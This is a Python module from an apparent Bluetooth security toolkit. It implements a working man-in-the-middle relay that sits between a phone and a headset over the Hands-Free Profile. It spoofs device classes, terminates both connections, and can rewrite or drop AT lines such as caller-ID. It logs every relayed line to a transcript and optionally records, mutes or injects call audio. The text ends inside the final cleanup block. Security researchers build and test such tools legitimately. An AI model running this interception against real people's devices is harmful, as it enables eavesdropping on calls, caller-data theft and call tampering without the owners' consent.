"""HFP MITM relay — AT plane (native HFP-HF, Phase 4 increment 3a).

BLEEP sits **between a phone (AG) and a headset (HF)** and relays the HFP AT plane,
with optional intercept/modify hooks and a transcript — the AT-plane analogue of the
GATT MITM engine (:mod:`bleep.ble_ops.le.gatt_relay`: ``GattRelay`` / ``Decision`` /
hooks / transcript). This module is the **hardware-free relay core** (increment 3a):
it operates on two line-oriented endpoints, so it is fully unit-testable with in-memory
fakes; the live orchestration (bring up both SLCs on two adapters, wire the real sockets)
is increment 3b.

Design: this is a **semantic relay**, not a
byte pass-through. Each side runs its own SLC *with BLEEP* (BRSF/BAC/CIND feature masks +
indicator indices are per-link), so BLEEP terminates both SLCs locally and relays the
post-SLC AT — translating ``+CIEV`` indicator indices between the two CIND maps. SLC
handshake lines that arrive mid-relay are answered locally (as a valid HFP-AG via
``hfp_commands.dispatch``, injected as ``answer_handshake``), never relayed.

Directions: ``hf_to_ag`` = headset→phone (call control: ATA/AT+CHUP/AT+VGS/phonebook/SMS);
``ag_to_hf`` = phone→headset (unsolicited: RING/+CLIP/+CCWA/+CIEV).

Provenance: HFP 1.9 §4.2 (SLC), §4.34–4.36 (unsolicited result codes); mirrors the GATT
relay hook/transcript model.
"""

from __future__ import annotations

import re
import socket
from typing import Callable, Dict, List, Optional, Sequence, Tuple

from bleep.core.log import print_and_log, LOG__GENERAL, LOG__USER, LOG__DEBUG
from bleep.core.event_log import log_event
from bleep.ble_ops.classic.at_server import (
    at_verb, is_slc_handshake, DEFAULT_PERSONALITY,
)

DIR_HF_TO_AG = "hf_to_ag"   # headset → phone (call control)
DIR_AG_TO_HF = "ag_to_hf"   # phone → headset (unsolicited)


class AtDecision:
    """A hook's verdict on one relayed AT line (mirrors :class:`gatt_relay.Decision`).

    ``pass`` — forward unchanged; ``replace`` — forward ``line`` instead; ``drop`` — do
    not forward. Use :data:`AT_PASS` / :func:`AT_REPLACE` / :func:`AT_DROP`.
    """

    __slots__ = ("action", "line")

    def __init__(self, action: str, line: Optional[str] = None):
        self.action = action
        self.line = line


AT_PASS = AtDecision("pass")


def AT_REPLACE(line: str) -> AtDecision:
    return AtDecision("replace", line)


def AT_DROP() -> AtDecision:
    return AtDecision("drop")


# A hook: ``hook(direction, verb, line) -> AtDecision | None`` (None == pass).
AtHook = Callable[[str, str, str], Optional[AtDecision]]


def build_at_hooks_from_specs(*, rewrite: Sequence[str] = (), block: Sequence[str] = ()) -> List[AtHook]:
    """Build AT hooks from CLI specs (mirrors :func:`gatt_relay.build_hooks_from_specs`).

    *rewrite*: ``"VERB=replacement line"`` → when ``at_verb(line) == VERB`` (case-insensitive),
    forward *replacement line* instead. *block*: ``"VERB"`` → drop lines with that verb.
    Verbs are matched as returned by :func:`at_verb` (e.g. ``+CLIP``, ``ATA`` → ``A``).
    Raises ``ValueError`` on a malformed spec (so a typo surfaces, not a silent no-op).
    """
    hooks: List[AtHook] = []

    for spec in rewrite:
        if "=" not in spec:
            raise ValueError(f"--rewrite must be VERB=replacement, got {spec!r}")
        verb, repl = spec.split("=", 1)
        verb = verb.strip().upper()
        if not verb:
            raise ValueError(f"--rewrite missing verb: {spec!r}")

        def _mk_rewrite(_verb: str, _repl: str) -> AtHook:
            def _hook(direction: str, v: str, line: str) -> Optional[AtDecision]:
                return AT_REPLACE(_repl) if v.upper() == _verb else None
            return _hook
        hooks.append(_mk_rewrite(verb, repl))

    for spec in block:
        verb = spec.strip().upper()
        if not verb:
            raise ValueError(f"--block missing verb: {spec!r}")

        def _mk_block(_verb: str) -> AtHook:
            def _hook(direction: str, v: str, line: str) -> Optional[AtDecision]:
                return AT_DROP() if v.upper() == _verb else None
            return _hook
        hooks.append(_mk_block(verb))

    return hooks


_CIEV_RE = re.compile(r"\+CIEV:\s*(\d+)\s*,\s*(-?\d+)", re.IGNORECASE)
_PLUS_VERB_RE = re.compile(r"\+[A-Z0-9]+")


def line_token(line: str) -> str:
    """Direction-agnostic match token for hooks. HF→AG lines are AT commands
    (``ATA`` → ``A``, ``AT+VGS=7`` → ``+VGS``, via :func:`at_verb`); AG→HF lines are
    **result codes** (``+CLIP: …`` → ``+CLIP``, ``RING`` → ``RING``, ``OK`` → ``OK``).
    Returns uppercase, or ``""`` if nothing recognizable."""
    v = at_verb(line)                       # AT commands (already uppercased)
    if v:
        return v
    s = line.strip().upper()
    if s.startswith("+"):
        m = _PLUS_VERB_RE.match(s)
        return m.group(0) if m else ""
    m = re.match(r"[A-Z][A-Z ]*", s)        # bare keyword (RING / OK / ERROR / BUSY / NO CARRIER)
    return m.group(0).strip() if m else ""


class CindTranslator:
    """Translate ``+CIEV: <idx>,<val>`` indicator indices between the two CIND maps.

    ``+CIEV`` indices are 1-based positions into each link's ``AT+CIND=?`` order. The phone
    (upstream) and the headset's advertised order (downstream) can differ, so an index from
    the phone must be remapped to the headset's index **for the same indicator name**. An
    indicator the downstream side doesn't have is dropped (returns ``None``).
    """

    def __init__(self, upstream_order: Sequence[str], downstream_order: Sequence[str]):
        self._up = [n.lower() for n in upstream_order]
        self._down = {n.lower(): i + 1 for i, n in enumerate(downstream_order)}

    def translate_ciev(self, line: str) -> Optional[str]:
        """Remap a ``+CIEV`` line; pass non-CIEV lines through unchanged; drop (``None``) an
        index out of the upstream range or an indicator absent downstream."""
        m = _CIEV_RE.match(line.strip())
        if not m:
            return line
        up_idx, val = int(m.group(1)), m.group(2)
        if up_idx < 1 or up_idx > len(self._up):
            return None
        name = self._up[up_idx - 1]
        down_idx = self._down.get(name)
        if down_idx is None:
            return None
        return f"+CIEV: {down_idx},{val}"


class HfpMitmRelay:
    """Relay the HFP AT plane between a phone (AG) and a headset (HF).

    *phone_ep* / *headset_ep* are line-oriented endpoints exposing
    ``recv_lines(timeout) -> (lines, closed)`` and ``send_line(line) -> bool``. In 3a they
    are in-memory fakes; in 3b they wrap the real sockets (phone = ``HfProbeSession`` line
    I/O, headset = raw AG socket). *cind* is an optional :class:`CindTranslator`;
    *answer_handshake(line)* locally answers an SLC-handshake line that arrives mid-relay.
    """

    def __init__(self, phone_ep, headset_ep, *, cind: Optional[CindTranslator] = None,
                 hooks: Sequence[AtHook] = (), answer_handshake: Optional[Callable[[str], None]] = None,
                 record_sink: Optional[Callable[[Dict], None]] = None, transparent: bool = False):
        self._phone = phone_ep          # upstream AG (real phone); BLEEP is HF to it
        self._headset = headset_ep      # downstream HF (real headset); BLEEP is AG to it
        self._cind = cind
        self._hooks: List[AtHook] = list(hooks)
        self._answer_handshake = answer_handshake
        # Transparent (pass-through) mode: forward EVERY line verbatim — do not answer the SLC
        # handshake locally and do not translate CIND indices. A faithful passive wire-tap (§13.8.10);
        # the two real peers negotiate one SLC end-to-end through BLEEP. Hooks still apply if given.
        self._transparent = transparent
        # Optional per-record sink, called as each line is relayed (not just at teardown), so a
        # live capture is tailable and survives an interrupt — see run_hfp_mitm's line-buffered file.
        self._record_sink = record_sink
        self.transcript: List[Dict] = []
        self.closed = False

    def add_hook(self, hook: AtHook) -> None:
        self._hooks.append(hook)

    def _record(self, direction: str, line: str, action: str, out: Optional[str] = None) -> None:
        rec = {"dir": direction, "line": line, "action": action, "out": out}
        self.transcript.append(rec)
        if self._record_sink is not None:
            try:
                self._record_sink(rec)
            except Exception:  # noqa: BLE001 — a sink error must never break the relay
                pass

    def _apply_hooks(self, direction: str, line: str) -> Optional[str]:
        """Run hooks in order; return the (possibly modified) line, or None to drop."""
        verb = line_token(line)
        cur = line
        for h in self._hooks:
            d = h(direction, verb, cur)
            if d is None or d.action == "pass":
                continue
            if d.action == "drop":
                return None
            if d.action == "replace":
                cur = d.line if d.line is not None else cur
        return cur

    def _relay_hf_to_ag(self, line: str) -> None:
        # SLC-handshake lines are answered locally (never relayed) — see §13.3 — UNLESS transparent,
        # where the handshake is forwarded so the two peers negotiate one SLC end-to-end (§13.8.10).
        if not self._transparent and is_slc_handshake(line):
            if self._answer_handshake is not None:
                self._answer_handshake(line)
            self._record(DIR_HF_TO_AG, line, "slc_local")
            return
        out = self._apply_hooks(DIR_HF_TO_AG, line)
        if out is None:
            self._record(DIR_HF_TO_AG, line, "drop")
            return
        ok = self._phone.send_line(out)
        self._record(DIR_HF_TO_AG, line, "replace" if out != line else "pass", out)
        if not ok:
            self.closed = True

    def _relay_ag_to_hf(self, line: str) -> None:
        work = line
        # Transparent mode forwards +CIEV verbatim: the headset learned the phone's real CIND order
        # directly (handshake was forwarded), so no index remap is needed — or wanted.
        if not self._transparent and self._cind is not None and line.strip().upper().startswith("+CIEV"):
            work = self._cind.translate_ciev(line)
            if work is None:
                self._record(DIR_AG_TO_HF, line, "drop_cind")
                return
        out = self._apply_hooks(DIR_AG_TO_HF, work)
        if out is None:
            self._record(DIR_AG_TO_HF, line, "drop")
            return
        ok = self._headset.send_line(out)
        self._record(DIR_AG_TO_HF, line, "replace" if out != line else "pass", out)
        if not ok:
            self.closed = True

    def pump_once(self, timeout: float = 0.5) -> int:
        """Relay one round from both endpoints; return the number of lines handled."""
        handled = 0
        hs_lines, hs_closed = self._headset.recv_lines(timeout)
        for ln in hs_lines:
            if ln.strip():
                self._relay_hf_to_ag(ln.strip())
                handled += 1
        ph_lines, ph_closed = self._phone.recv_lines(timeout)
        for ln in ph_lines:
            if ln.strip():
                self._relay_ag_to_hf(ln.strip())
                handled += 1
        if hs_closed or ph_closed:
            self.closed = True
        return handled

    def run(self, stop=None, idle_timeout: float = 0.5) -> Dict:
        """Pump until an endpoint closes or *stop* is set; return a summary + transcript."""
        try:
            while not self.closed:
                if stop is not None and getattr(stop, "is_set", lambda: False)():
                    break
                self.pump_once(idle_timeout)
        finally:
            dropped = sum(1 for r in self.transcript if r["action"].startswith("drop"))
            modified = sum(1 for r in self.transcript if r["action"] == "replace")
            log_event("hfp", "mitm", detail={"relayed": len(self.transcript),
                      "dropped": dropped, "modified": modified})
        return {"relayed": len(self.transcript), "dropped": dropped,
                "modified": modified, "transcript": self.transcript}


# --- 3b: live-socket endpoint adapters (wrap a connected RFCOMM socket as a line endpoint) ---

def _split_lines(buf: str) -> Tuple[List[str], str]:
    """Split on CR/LF; return (complete lines, trailing fragment)."""
    norm = buf.replace("\r\n", "\n").replace("\r", "\n")
    parts = norm.split("\n")
    rest = parts.pop()
    return parts, rest


class SocketLineEndpoint:
    """Line-oriented endpoint over a connected RFCOMM socket, for :class:`HfpMitmRelay`.

    ``recv_lines(timeout)`` buffers partial reads and returns complete lines + a *closed*
    flag; ``send_line`` writes with role-appropriate framing. *tx* selects the TX framing:
    ``"cr"`` (``<line>\\r`` — AT **commands**, e.g. to the phone) or ``"crlf"``
    (``\\r\\n<line>\\r\\n`` — AT **responses/unsolicited**, e.g. to the headset).
    """

    def __init__(self, sock: socket.socket, *, tx: str = "cr", label: str = "", initial: str = ""):
        self._sock = sock
        # Seed with any bytes already read past the SLC by the session that owned the socket
        # (e.g. an initial +CIEV the AG sent after the last SLC command) so they aren't lost.
        self._buf = initial or ""
        self._tx = tx
        self.label = label

    def recv_lines(self, timeout: float) -> Tuple[List[str], bool]:
        # Always drain the buffer (incl. seeded `initial` data) even when recv times out,
        # so a line already buffered is emitted rather than stranded.
        closed = False
        try:
            self._sock.settimeout(max(0.01, timeout))
            chunk = self._sock.recv(1024)
            if not chunk:
                closed = True
            else:
                self._buf += chunk.decode("latin-1", "replace")
        except socket.timeout:
            pass
        except OSError:
            closed = True
        lines, self._buf = _split_lines(self._buf)
        return [ln for ln in lines if ln.strip()], closed

    def send_line(self, line: str) -> bool:
        payload = line.strip()
        data = ("\r\n" + payload + "\r\n") if self._tx == "crlf" else (payload + "\r")
        try:
            self._sock.sendall(data.encode("latin-1"))
            return True
        except OSError:
            return False


def make_mitm_relay(phone_sock, headset_sock, *, phone_cind_order: Optional[Sequence[str]] = None,
                    headset_cind_order: Optional[Sequence[str]] = None,
                    hooks: Sequence[AtHook] = (),
                    answer_handshake: Optional[Callable[[str], None]] = None,
                    phone_initial: str = "", headset_initial: str = "",
                    record_sink: Optional[Callable[[Dict], None]] = None,
                    transparent: bool = False) -> HfpMitmRelay:
    """Wire two connected RFCOMM sockets into a relay (3b): *phone_sock* (BLEEP=HF, we send
    AT **commands** to it) and *headset_sock* (BLEEP=AG, we send **responses** to it). When
    both CIND orders are given, a :class:`CindTranslator` remaps ``+CIEV`` indices.
    *phone_initial* / *headset_initial* seed each endpoint with bytes the SLC phase already read
    past the handshake (so an initial unsolicited code isn't lost)."""
    phone_ep = SocketLineEndpoint(phone_sock, tx="cr", label="phone", initial=phone_initial)
    headset_ep = SocketLineEndpoint(headset_sock, tx="crlf", label="headset", initial=headset_initial)
    cind = None
    if phone_cind_order and headset_cind_order:
        cind = CindTranslator(phone_cind_order, headset_cind_order)
    return HfpMitmRelay(phone_ep, headset_ep, cind=cind, hooks=list(hooks),
                        answer_handshake=answer_handshake, record_sink=record_sink,
                        transparent=transparent)


# --- 3b-2: AG-side helpers. The AG *responds* to the HF's SLC handshake regardless of which side
#     opened RFCOMM (the HF always sends AT+BRSF first), so one responder serves both the inbound
#     (peer-initiated) and outbound (BLEEP-initiated / 3b-2) cases. ---

_AG_EOL = "\r\n"


def _new_ag_state(persona):
    """Fresh :class:`HfpAgState` seeded from the persona's ``hfp.ag_features`` (plain defaults
    when absent/bad), so ``+BRSF`` reflects the AG we present to the headset."""
    from bleep.ble_ops.classic.hfp_state import HfpAgState, ag_feature_bitmask
    hfp_cfg = getattr(persona, "hfp", None) or {}
    try:
        return HfpAgState(ag_features=ag_feature_bitmask(hfp_cfg.get("ag_features", [])))
    except Exception:  # noqa: BLE001 — bad/absent hfp cfg → plain AG defaults
        return HfpAgState()


def ag_answer_line(sock, state, persona, line: str) -> None:
    """Answer one received HF line as a **valid HFP-AG** (``hfp_commands.dispatch`` against
    *state*), writing the Reply (lines, trailer, unsolicited) to *sock*.

    This is the correct AG responder — ``ATPersonality.response_for`` has no SLC rules and returns
    the persona fallback ("garbage"), which a real headset rejects. Shared by the SLC handshake
    (:func:`_answer_ag_slc`) and the relay's stray-handshake answers so both stay spec-valid.
    """
    from bleep.ble_ops.classic.hfp_commands import dispatch as _dispatch
    reply = _dispatch(state, persona, line)
    out = list(reply.lines) + ([reply.trailer] if reply.trailer else []) \
        + list(getattr(reply, "unsolicited", ()))
    for ln in out:
        sock.sendall((_AG_EOL + ln + _AG_EOL).encode("latin-1"))


def _answer_ag_slc(sock, persona, *, timeout: float = 12.0, state=None):
    """Answer the HF's SLC handshake as a valid HFP-AG until the SLC is established (``AT+CMER``).

    Works on any connected RFCOMM socket — inbound (``SppManager`` NewConnection) or outbound
    (``connect_headset_ag`` / 3b-2); the HF always sends ``AT+BRSF`` first, so BLEEP only responds.
    Returns ``(leftover, state)``: *leftover* = bytes read past the SLC (seeds the relay endpoint so
    no post-SLC line, e.g. an initial ``+CIEV``, is lost — mirrors the 3b buffer-seed); *state* is
    the live :class:`HfpAgState` the relay reuses for stray-handshake answers.
    """
    import time as _time
    if state is None:
        state = _new_ag_state(persona)
    buf = ""
    try:
        sock.settimeout(8.0)
    except OSError:
        pass
    deadline = _time.monotonic() + timeout
    while not state.slc_established and _time.monotonic() < deadline:
        try:
            chunk = sock.recv(1024)
        except Exception:  # noqa: BLE001
            break
        if not chunk:
            break
        buf += chunk.decode("latin-1", "replace")
        lines, buf = _split_lines(buf)
        for i, ln in enumerate(lines):
            stripped = ln.strip()
            if stripped:
                ag_answer_line(sock, state, persona, stripped)
            if state.slc_established:
                # SLC up mid-chunk: preserve any remaining lines (e.g. a piggybacked +CIEV)
                # as leftover so the relay — not the AG responder — handles them.
                tail = lines[i + 1:]
                if tail:
                    buf = "\r\n".join(tail) + "\r\n" + buf
                break
    return buf, state


def connect_headset_ag(headset_mac: str, headset_adapter: Optional[str] = None, *,
                       timeout: float = 8.0) -> Tuple[object, int]:
    """AG-initiated SLC (3b-2): open an outbound RFCOMM to the headset's HFP-HF so BLEEP (the AG)
    establishes the link a true HF headset expects *it* to initiate (plan §13.8.8, method B).

    SDP-resolves the headset's HFP-HF (``0x111E``) RFCOMM channel, then opens the socket with
    :func:`rfcomm_open_with_profile_release` — adapter-pinned and keeping the channel free of
    bluetoothd's re-autoconnect (the ``br-connection-unknown``/EBUSY class seen on-air). The caller
    answers the HF handshake with :func:`_answer_ag_slc`. Returns ``(sock, channel)``; raises on no
    channel or connect failure (``run_hfp_mitm`` retries / falls back per ``headset_mode``).
    """
    from bleep.ble_ops.classic.sdp import discover_service_channel_ex
    from bleep.ble_ops.classic.connect import rfcomm_open_with_profile_release
    from bleep.bt_ref.constants import HFP_HANDS_FREE_UUID
    res = discover_service_channel_ex(headset_mac, "0x111E")
    channel = getattr(res, "channel", None) if res is not None else None
    if not channel:
        raise RuntimeError(f"no HFP-HF (0x111E) RFCOMM channel on {headset_mac} via SDP")
    sock = rfcomm_open_with_profile_release(
        headset_mac, int(channel),
        release_uuid=HFP_HANDS_FREE_UUID.lower(),   # release the headset's HF service (symmetry w/ probe_ag's 0x111F)
        adapter=headset_adapter, timeout=timeout,
        acl_timeout=timeout + 12,
    )
    return sock, int(channel)


def presentation_enable_cmds(ag_state) -> List[str]:
    """Fix 2 (pure): the AT commands BLEEP (as HF) sends to the phone so it emits call-presentation
    unsolicited codes the relay can act on — ``+CLIP`` (caller-ID), ``+CCWA`` (call-waiting).

    **2a**: always ``AT+CLIP=1`` so caller-ID is presented regardless of the headset. **2b**: mirror
    what the headset itself requested during its locally-answered SLC (``AT+CCWA=1`` when it set
    ``ccwa_enabled``; its CLIP enable is already covered by 2a). De-duplicated, order-stable. The
    phone only sends these codes once an HF enables them, but each side's SLC is terminated locally
    (§13.3), so without this bridge the headset's enable never reaches the phone (the on-air gap).
    """
    cmds = ["AT+CLIP=1"]                                       # 2a baseline (unconditional)
    if ag_state is not None and getattr(ag_state, "ccwa_enabled", False):
        cmds.append("AT+CCWA=1")                               # 2b: headset asked for call-waiting
    seen, out = set(), []
    for c in cmds:
        if c not in seen:
            seen.add(c)
            out.append(c)
    return out


# --- 3b: live orchestration (register HF; headset via inbound-accept and/or AG-initiated SLC). ---

def run_hfp_mitm(*, phone_adapter: str = "hci1", headset_adapter: str = "hci0",
                 phone_mac: Optional[str] = None, headset_mac: Optional[str] = None,
                 hooks: Sequence[AtHook] = (), record: Optional[str] = None,
                 personality=None, set_cod: bool = True, ready_timeout: float = 60.0,
                 headset_mode: str = "auto", relay_mode: str = "semantic",
                 relay_audio: bool = False, audio_codec: str = "cvsd",
                 record_audio_dir: Optional[str] = None, mute: Optional[str] = None,
                 inject: Optional[Dict] = None, stop=None) -> Dict:
    """LIVE HFP MITM: present HFP-HF (``0x111E``, to the phone) + HFP-AG (``0x111F``, to the
    headset) at once (dual-role proven viable — plan §13.8.1), bring up both links, then relay
    with :class:`HfpMitmRelay`. Blocks until an endpoint closes or *stop* is set.

    *relay_mode* — ``"semantic"`` (default): BLEEP terminates each SLC locally, translates CIND,
    and bridges call-presentation (the active MITM; on-air-proven). ``"transparent"`` (§13.8.10):
    BLEEP does **not** terminate the SLCs — it byte-pipes the two sockets verbatim so the phone-AG
    and headset-HF negotiate one SLC end-to-end through BLEEP, logging every line. A faithful
    passive wire-tap for troubleshooting embedded/headless HFP; ``--rewrite``/``--block`` still apply.
    """
    import threading
    import time as _time
    import json as _json

    from bleep.dbuslayer.hfp_hf_profile import HfpHfManager
    from bleep.dbuslayer.spp_profile import SppManager
    from bleep.ble_ops.classic.hfp_client import HfProbeSession, HfpAgReport, _run_hfp_slc
    from bleep.ble_ops.classic import hfp_state as _hs
    from bleep.bt_ref.constants import HFP_AUDIO_GATEWAY_UUID
    try:
        from gi.repository import GLib
    except ImportError:  # pragma: no cover
        GLib = None

    persona = personality or DEFAULT_PERSONALITY
    transparent = (relay_mode or "semantic").lower() == "transparent"
    st: Dict = {"phone_sock": None, "phone_sess": None, "phone_cind": None, "phone_initial": "",
                "headset_sock": None, "headset_cind": list(_hs.CIND_ORDER), "headset_initial": "",
                "ag_state": None}
    phone_ready, headset_ready = threading.Event(), threading.Event()

    def _on_phone(device, sock, _props):
        if transparent:
            # Do NOT drive the SLC: forward the headset's AT+BRSF through to the phone instead
            # (one end-to-end SLC). Just capture the raw socket.
            st["phone_sock"] = sock
            print_and_log("[hfp-mitm] phone (HF side) connected [transparent — SLC not terminated]",
                          LOG__USER)
            phone_ready.set()
            return
        probe = HfpAgReport(mac=phone_mac or "", channel=0)
        sess = HfProbeSession(sock, report=probe)
        try:
            _run_hfp_slc(sess, probe)
            st["phone_cind"] = probe.slc.get("cind_order") or list(_hs.CIND_ORDER)
        except Exception as exc:  # noqa: BLE001
            print_and_log(f"[hfp-mitm] phone SLC error: {exc}", LOG__GENERAL)
        # Preserve any bytes the SLC read past its last command (e.g. an initial +CIEV).
        st["phone_initial"] = getattr(sess, "_buf", "") or ""
        st["phone_sock"] = sock
        st["phone_sess"] = sess          # kept so Fix 2 can enable +CLIP/+CCWA post-SLC
        print_and_log(f"[hfp-mitm] phone (HF side) connected; CIND={st['phone_cind']}", LOG__USER)
        phone_ready.set()

    def _on_headset(device_path, sock, _props):
        # Inbound (peer-initiated): answer the HF's SLC handshake as the AG until +CMER.
        if headset_ready.is_set():          # the initiate path already won the race
            try:
                sock.close()
            except Exception:  # noqa: BLE001
                pass
            return
        if transparent:
            # Do NOT answer the SLC: the headset's handshake is forwarded to the phone.
            st["headset_sock"] = sock
            print_and_log("[hfp-mitm] headset (AG side) connected [inbound, transparent]", LOG__USER)
            headset_ready.set()
            return
        st["headset_initial"], st["ag_state"] = _answer_ag_slc(sock, persona)
        st["headset_sock"] = sock
        print_and_log("[hfp-mitm] headset (AG side) connected [inbound]; SLC answered", LOG__USER)
        headset_ready.set()

    def _initiate_headset_loop():
        # Outbound (BLEEP-initiated / 3b-2): a true HF headset expects the AG to open the SLC.
        import time as _t
        deadline = _t.monotonic() + ready_timeout
        attempt = 0
        while not headset_ready.is_set() and _t.monotonic() < deadline:
            attempt += 1
            try:
                sock, ch = connect_headset_ag(headset_mac, headset_adapter)
            except Exception as exc:  # noqa: BLE001
                print_and_log(f"[hfp-mitm] headset AG-initiate attempt {attempt} failed: {exc}",
                              LOG__DEBUG)
                _t.sleep(3.0)
                continue
            if headset_ready.is_set():      # inbound-accept won while we connected
                try:
                    sock.close()
                except Exception:  # noqa: BLE001
                    pass
                return
            if transparent:
                # Do NOT answer: forward the headset's handshake to the phone (one end-to-end SLC).
                st["headset_sock"] = sock
                print_and_log(f"[hfp-mitm] headset (AG side) connected [initiated, ch {ch}, transparent]",
                              LOG__USER)
                headset_ready.set()
                return
            st["headset_initial"], st["ag_state"] = _answer_ag_slc(sock, persona)
            st["headset_sock"] = sock
            print_and_log(f"[hfp-mitm] headset (AG side) connected [initiated, ch {ch}]; "
                          "SLC answered", LOG__USER)
            headset_ready.set()
            return

    def _bridge_phone_presentation():
        """Fix 2 — make the phone emit call-presentation unsolicited codes (``+CLIP`` caller-ID,
        ``+CCWA`` call-waiting) so the relay (and its rewrite/block hooks) can act on them.

        An AG only sends these if an HF enabled them, but each side's SLC is terminated locally
        here (§13.3), so the headset's enable never reached the phone. **2a**: always enable CLIP
        so the phone presents caller-ID (demo + forensic visibility), regardless of the headset.
        **2b**: additionally mirror what the *headset itself* asked for during its locally-answered
        SLC — tracked on ``ag_state`` (``clip_enabled``/``ccwa_enabled``) — so the phone's behaviour
        matches the real HF. (A ``AT+CLIP=1`` the headset sends *after* its SLC is not a handshake
        verb and already relays normally; this only bridges the *during-SLC* enable that was
        consumed locally.)
        """
        sess = st.get("phone_sess")
        if sess is None:
            return
        sent = []
        for c in presentation_enable_cmds(st.get("ag_state")):
            try:
                sess.command(c, timeout=3.0)
                sent.append(c)
            except Exception:  # noqa: BLE001 — a failed enable must not abort the relay
                pass
        # Re-capture any bytes left past the responses so the relay endpoint doesn't lose them.
        st["phone_initial"] = getattr(sess, "_buf", st.get("phone_initial", "")) or ""
        if sent:
            print_and_log(f"[hfp-mitm] enabled call-presentation on the phone: {', '.join(sent)} "
                          "(2a CLIP + 2b headset-mirror)", LOG__USER)

    hf_mgr = HfpHfManager(on_connect=_on_phone)
    ag_mgr = SppManager(on_connect=_on_headset, uuid=HFP_AUDIO_GATEWAY_UUID,
                        role="server", name="BLEEP-AG")
    adps = []
    if set_cod:
        try:
            from bleep.dbuslayer.adapter import system_dbus__bluez_adapter as _Adapter
            # phone side presents Audio/Hands-Free (so the phone routes to us, as serve_hf);
            # headset side presents Phone/smartphone (so the headset connects to us as its AG).
            for hci, cod in ((phone_adapter, 0x4C0408), (headset_adapter, 0x5A020C)):
                a = _Adapter(hci)
                if a.set_class_value(int(cod)):
                    adps.append(a)
        except Exception as exc:  # noqa: BLE001
            print_and_log(f"[hfp-mitm] CoD set skipped: {exc}", LOG__DEBUG)

    loop = GLib.MainLoop() if GLib else None
    loop_thr = threading.Thread(target=loop.run, daemon=True) if loop else None

    headset_mode_norm = (headset_mode or "auto").lower()
    if headset_mode_norm not in ("auto", "initiate", "accept"):
        headset_mode_norm = "auto"
    do_accept = headset_mode_norm in ("accept", "auto")       # peer (headset) initiates HFP → we accept
    do_initiate = headset_mode_norm in ("initiate", "auto")   # 3b-2: we open the SLC to the headset
    summary: Dict = {"phone_mac": phone_mac, "headset_mac": headset_mac,
                     "phone_adapter": phone_adapter, "headset_adapter": headset_adapter,
                     "headset_mode": headset_mode_norm,
                     "relay_mode": "transparent" if transparent else "semantic"}
    init_thr = None
    rec_fh = None               # line-buffered transcript file (Fix 1), closed in finally
    audio_thr = None            # 3c SCO call-audio relay thread (--relay-audio), stopped in finally
    audio_stop = threading.Event()
    try:
        hf_mgr.register()
        if do_accept:
            ag_mgr.register()
        if loop_thr:
            loop_thr.start()                                  # GLib loop drives inbound NewConnection
        if do_initiate:
            init_thr = threading.Thread(target=_initiate_headset_loop, daemon=True)
            init_thr.start()
        print_and_log(f"[hfp-mitm] HF 0x111E registered; headset-mode={headset_mode_norm} "
                      f"(accept={do_accept}, initiate={do_initiate}); waiting for the phone "
                      "and headset…", LOG__USER)
        ok = phone_ready.wait(ready_timeout) and headset_ready.wait(ready_timeout)
        if not ok:
            summary["error"] = (f"timed out waiting for both SLCs "
                                f"(phone={phone_ready.is_set()}, headset={headset_ready.is_set()})")
            print_and_log(f"[hfp-mitm] {summary['error']}", LOG__USER)
            return summary
        # Fix 2 — enable call-presentation (+CLIP / +CCWA) on the phone before relaying, so the
        # hooks have something to act on (the earlier on-air run saw RING/+CIEV relay but no +CLIP).
        # Skipped in transparent mode: BLEEP injects nothing — the headset's own AT+CLIP=1 is forwarded.
        if not transparent:
            _bridge_phone_presentation()
        # Fix 1 — open the transcript line-buffered and feed it as each line is relayed, so the file
        # is complete even when the operator Ctrl-C's mid-call (the old post-run() write was skipped
        # by the KeyboardInterrupt that unwinds relay.run()).
        if record:
            try:
                rec_fh = open(record, "w", encoding="utf-8", buffering=1)
            except OSError as exc:
                print_and_log(f"[hfp-mitm] transcript open failed: {exc}", LOG__USER)
                rec_fh = None

        # Codec auto-detect (3c): when --audio-codec auto, latch the negotiated codec from the
        # relayed +BCS so the SCO relay opens its air-mode to match (CVSD→Transparent as needed).
        negotiated = None
        if relay_audio and str(audio_codec).lower() == "auto":
            from bleep.ble_ops.classic.hfp_audio import NegotiatedCodec
            negotiated = NegotiatedCodec()

        def _rec_sink(rec):
            if negotiated is not None:
                negotiated.observe(rec)            # sniff +BCS for codec auto-detect
            if rec_fh is not None:
                try:
                    rec_fh.write(_json.dumps(rec) + "\n")
                    rec_fh.flush()
                except OSError:
                    pass

        relay = make_mitm_relay(st["phone_sock"], st["headset_sock"],
                                # transparent: no local CIND translation + no local SLC answering —
                                # the two peers negotiate one SLC end-to-end through BLEEP.
                                phone_cind_order=(None if transparent else st["phone_cind"]),
                                headset_cind_order=(None if transparent else st["headset_cind"]),
                                hooks=hooks,
                                answer_handshake=(None if transparent else
                                                  (lambda ln: ag_answer_line(st["headset_sock"], st["ag_state"], persona, ln))),
                                phone_initial=st["phone_initial"], headset_initial=st["headset_initial"],
                                record_sink=(_rec_sink if (rec_fh is not None or negotiated is not None)
                                             else None),
                                transparent=transparent)
        if rec_fh is not None:
            summary["record"] = record
        print_and_log(
            "[hfp-mitm] both links up — transparent passthrough (verbatim wire-tap, Ctrl-C to stop)"
            if transparent else
            "[hfp-mitm] both SLCs up — relaying the AT plane (Ctrl-C to stop)", LOG__USER)
        # 3c — SCO call-audio relay alongside the AT plane: accept the phone's (e)SCO + originate
        # the headset's, pipe frames both ways (CVSD passthrough). ROE-gated by the caller; stopped
        # in finally (so it ends when the AT relay does, on stop/close/Ctrl-C).
        if relay_audio:
            from bleep.ble_ops.classic.hfp_audio import sco_relay
            audio_thr = threading.Thread(
                target=lambda: sco_relay(phone_adapter=phone_adapter, headset_mac=headset_mac,
                                         headset_adapter=headset_adapter, codec=audio_codec,
                                         record_dir=record_audio_dir,
                                         codec_source=(negotiated.resolve if negotiated else None),
                                         mute=mute, inject=inject, stop=audio_stop),
                name="sco-relay", daemon=True)
            audio_thr.start()
            print_and_log(f"[hfp-mitm] SCO audio relay armed (--relay-audio, codec={audio_codec}"
                          f"{', record→' + record_audio_dir if record_audio_dir else ''}"
                          f"{', MUTE ' + mute if mute else ''}"
                          f"{', INJECT ' + ','.join(sorted(inject)) if inject else ''})",
                          LOG__USER)
            summary["relay_audio"] = True
            if record_audio_dir:
                summary["record_audio"] = record_audio_dir
            if mute:
                summary["mute"] = mute
            if inject:
                summary["inject"] = sorted(inject)
        result = relay.run(stop=stop)
        summary.update(result)
    finally:
        audio_stop.set()                       # end the SCO audio relay with the AT relay
        if audio_thr is not None:
            try:
                audio_thr.join(2.5)
            except Exception:  # noqa: BLE001
                pass
